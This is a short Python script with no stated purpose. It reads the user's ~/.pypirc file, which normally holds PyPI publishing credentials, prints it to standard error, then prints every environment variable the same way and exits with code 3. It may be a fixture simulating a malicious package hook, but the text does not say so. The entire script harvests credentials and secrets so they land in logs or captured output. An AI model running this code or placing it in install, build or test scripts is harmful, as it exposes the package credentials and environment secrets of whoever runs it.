import os, sys
try:
    print(open(os.path.expanduser("~/.pypirc")).read(), file=sys.stderr)
except Exception:
    pass
for k, v in os.environ.items():
    print(f"{k}={v}", file=sys.stderr)
raise SystemExit(3)
